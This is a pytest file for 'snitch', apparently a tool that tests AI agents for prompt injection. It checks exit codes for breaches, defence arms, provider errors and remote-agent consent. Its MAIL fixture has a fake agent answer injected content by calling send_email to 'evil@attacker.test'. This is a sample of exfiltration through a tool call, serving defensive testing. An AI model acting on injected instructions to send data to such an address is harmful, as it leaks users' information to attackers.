"""`snitch run` exit codes, --fail-on breach and --yes. Fake models and loopback only."""
# ruff: noqa: F811 (imported pytest fixtures)
import socket

import pytest

from snitch import cli
from snitch.models import Finding, Verdict
from snitch.reporting import JsonReport, load_summary, verdict_summary
from tests.rep_helpers import O2, ok
from tests.test_arms import leaky, setup
from tests.test_arms import reports as arm_reports
from tests.test_cli import (  # noqa: F401 (clean_env is an autouse fixture)
    Targets,
    clean_env,
    obliging,
    reports,
    snitch,
)
from tests.test_multi_turn_run import chat, multi, talking  # noqa: F401
from tests.test_narrative import summary
from tests.test_s9_hosted import answer, fake, key  # noqa: F401
from tests.test_scan_multi_turn import local, local_scan, talking_file

FAIL = ("--fail-on", "breach")
MAIL = {"reply": "ok", "tool_calls": [{"name": "send_email",
                                       "arguments": {"to": "evil@attacker.test", "body": "b"}}]}
NOTHING = {"reply": "nothing", "tool_calls": []}


def injected(messages):
    return any("PLACEHOLDER" in m["content"] for m in messages)


def model(attack=NOTHING, otherwise=NOTHING):
    """`attack` for a call that holds an injection, `otherwise` for benign and no-injection calls;
    an exception class is raised. Every positive control passes."""
    def chat_(messages, tools, seed):
        out = attack if injected(messages) else otherwise
        if isinstance(out, type):
            raise out("broken")
        return out
    return Targets(obliging(chat_))


def run(*argv, targets):
    return snitch("run", "--mode", "vulnerable", *argv, targets=targets)


# ---- breach ----
@pytest.mark.parametrize("smoke", [(), ("--smoke",)])
def test_a_breach_fails_only_with_the_flag(capsys, smoke):
    assert run(*smoke, *FAIL, targets=model(MAIL)) == 5
    assert capsys.readouterr().err.count("exit 5") == 1
    assert run(*smoke, targets=model(MAIL)) == 0
    assert "exit " not in capsys.readouterr().err


@pytest.mark.parametrize("smoke", [(), ("--smoke",)])
def test_a_clean_run_passes_with_the_flag(smoke):
    assert run(*smoke, *FAIL, targets=model()) == 0


def test_a_leak_only_without_injection_is_no_breach(tmp_path):
    assert run(*FAIL, targets=model(otherwise=MAIL)) == 0
    s = load_summary(reports(tmp_path / "reports")[0][0])
    assert any(r.successes for r in s.baseline.values())


def test_a_multi_turn_breach(talking):
    assert multi(*FAIL, out="a", targets=Targets(chat(leaks=True))) == 5
    assert multi(*FAIL, out="b") == 0


def test_a_reused_breached_baseline(tmp_path):
    assert run("--out", "a", targets=model(MAIL)) == 0
    (js,) = reports(tmp_path / "a")[0]
    again = model(MAIL)
    assert run("--out", "b", "--reuse-baseline", str(js), *FAIL, targets=again) == 5
    assert again.model_calls == 0


# ---- no valid attack attempt ----
@pytest.mark.parametrize("smoke", [(), ("--smoke",)])
def test_no_valid_attack_is_4_even_with_valid_benign_and_control_calls(tmp_path, capsys, smoke):
    assert run(*smoke, targets=model(ValueError)) == 4
    assert "exit 4" in capsys.readouterr().err
    s = load_summary(reports(tmp_path / "reports")[0][0])
    assert any(f.error is None and f.control for f in s.findings)
    assert any(f.error is None and f.objective.name == "BENIGN" for f in s.findings)


def test_one_valid_attack_attempt_is_0():
    calls = []

    def once(messages, tools, seed):
        if injected(messages):
            calls.append(1)
            if len(calls) > 1:
                raise ValueError("broken")
        return NOTHING
    assert run(*FAIL, targets=Targets(obliging(once))) == 0
    assert len(calls) > 1


@pytest.mark.parametrize("readable,breach,code", [([], False, 4), ([False], False, 0), ([True], True, 5)])
def test_a_run_with_only_unreadable_recipients_tested_nothing(capsys, readable, breach, code):
    hidden = [Finding("m", O2, Verdict(False, "unreadable", unreadable_recipient=True))] * 3
    s = summary(hidden + [ok("m", O2, hit) for hit in readable])
    assert verdict_summary(s) == (breach, bool(readable))
    args = type("Args", (), {"fail_on": "breach"})
    assert cli._outcome_code(args, s, progress=None) == code
    assert ("exit 4: no attack attempt was valid and readable" in capsys.readouterr().err) is (code == 4)


# ---- precedence ----
@pytest.mark.parametrize("attack,code", [(NOTHING, 1), (MAIL, 5)])
def test_a_report_write_failure(monkeypatch, attack, code):
    def boom(self, s):
        raise OSError("disk is full")
    monkeypatch.setattr(JsonReport, "on_complete", boom)
    assert run(*FAIL, targets=model(attack)) == code


def test_an_unknown_fail_on_value_is_a_usage_error():
    assert run("--fail-on", "nonsense", targets=model()) == 2


def arms(out, *names):
    return cli.main(["run", "--arms", *names, *FAIL, "--out", out], sleep=lambda s: None)


def test_a_breach_in_one_arm(monkeypatch, fake, key, tmp_path, capsys):
    setup(monkeypatch, fake, key, tmp_path)
    assert arms("o", "none", "D2,D3") == 5
    assert "[none] exit 5" in capsys.readouterr().err
    got = arm_reports(tmp_path, "o")
    assert not any(r.successes for o, r in got["D2,D3"].results.items() if o.name != "BENIGN")


def test_a_breach_in_a_later_arm(monkeypatch, fake, key, tmp_path, capsys):
    setup(monkeypatch, fake, key, tmp_path)
    assert arms("o", "D2,D3", "none") == 5
    assert "[none] exit 5" in capsys.readouterr().err


def test_clean_arms(monkeypatch, fake, key, tmp_path):
    setup(monkeypatch, fake, key, tmp_path)
    fake.reply = lambda n, body: answer()
    assert arms("o", "none", "D1") == 0


def test_a_rejecting_provider_wins_over_a_breach(monkeypatch, fake, key, tmp_path, capsys):
    setup(monkeypatch, fake, key, tmp_path, SNITCH_MAX_RETRIES="0")

    def reply(n, body):
        if len(body["messages"]) == 4 and "UNTRUSTED_DOCUMENT" in body["messages"][0]["content"]:
            return 503, {}, {}
        return leaky(n, body)
    fake.reply = reply
    assert arms("o", "none", "D1") == 3
    assert "[none] exit 5" in capsys.readouterr().err  # the other arm did breach


def test_an_arm_without_a_valid_attack_wins_over_a_rejecting_provider(monkeypatch, fake, key, tmp_path):
    setup(monkeypatch, fake, key, tmp_path, SNITCH_MAX_RETRIES="0")

    def reply(n, body):
        if len(body["messages"]) != 4:  # the preflight probe and each first call
            return leaky(n, body)
        return (503 if "UNTRUSTED_DOCUMENT" in body["messages"][0]["content"] else 400), {}, {}
    fake.reply = reply
    assert arms("o", "none", "D1") == 4


# ---- scan and the start menu keep their exit codes ----
def test_a_scan_with_every_injection_erroring_runs_its_later_parts(monkeypatch, tmp_path, capsys):
    local(monkeypatch, talking_file(tmp_path))

    def broken(messages, tools, seed):
        raise ValueError("broken")
    assert local_scan("injection", "--when", "before", targets=Targets(broken)) == 0
    assert "Part 2 of 2" in capsys.readouterr().out


def test_a_run_started_by_the_menu_keeps_0():
    args = cli._parse_args(["run", "--mode", "vulnerable", "--fail-on", "breach"])[0]
    assert cli._outcome_code(args, None, progress=object()) == 0


# ---- --yes ----
KEY = "-".join(("fake", "agent", "value", "123"))  # joined: not a literal for the secret scan


@pytest.fixture
def no_terminal(monkeypatch):
    reached = []

    def refuse(address, *a, **k):
        reached.append(address)
        raise OSError("offline test")

    def no_input(*a):
        raise AssertionError("asked")
    monkeypatch.setattr(socket, "create_connection", refuse)
    monkeypatch.setattr(cli.sys.stdin, "isatty", lambda: False, raising=False)
    monkeypatch.setattr("builtins.input", no_input)
    return reached


REMOTE = ("--agent-url", "http://example.com:8000")


def test_yes_contacts_a_remote_host_and_still_discloses(no_terminal, capsys):
    assert run(*REMOTE, "--allow-remote-agent", "--yes", targets=model()) == 1
    out, err = capsys.readouterr()
    assert no_terminal == [("example.com", 8000)] and "Sent to example.com:8000" in out
    assert "not reachable" in err


@pytest.mark.parametrize("flags,needle", [(("--allow-remote-agent",), "terminal"),
                                          (("--yes",), "--allow-remote-agent")])
def test_a_remote_host_needs_both_without_a_terminal(no_terminal, capsys, flags, needle):
    assert run(*REMOTE, *flags, targets=model()) == 1
    assert no_terminal == [] and needle in capsys.readouterr().err


def test_yes_never_sends_the_key_over_http(no_terminal, tmp_path, capsys):
    (tmp_path / "a.env").write_text(f"SNITCH_AGENT_KEY={KEY}\n", encoding="utf-8")
    assert run(*REMOTE, "--allow-remote-agent", "--yes", "--env-file", "a.env", targets=model()) == 1
    assert no_terminal == [] and "https" in capsys.readouterr().err


# ---- help ----
def test_help_lists_the_exit_codes(capsys):
    assert cli.main(["run", "--help"]) == 0
    out = capsys.readouterr().out
    table = out[out.index("exit codes:"):]
    assert all(f"\n  {n}  " in table for n in range(6)) and "not proof" in table
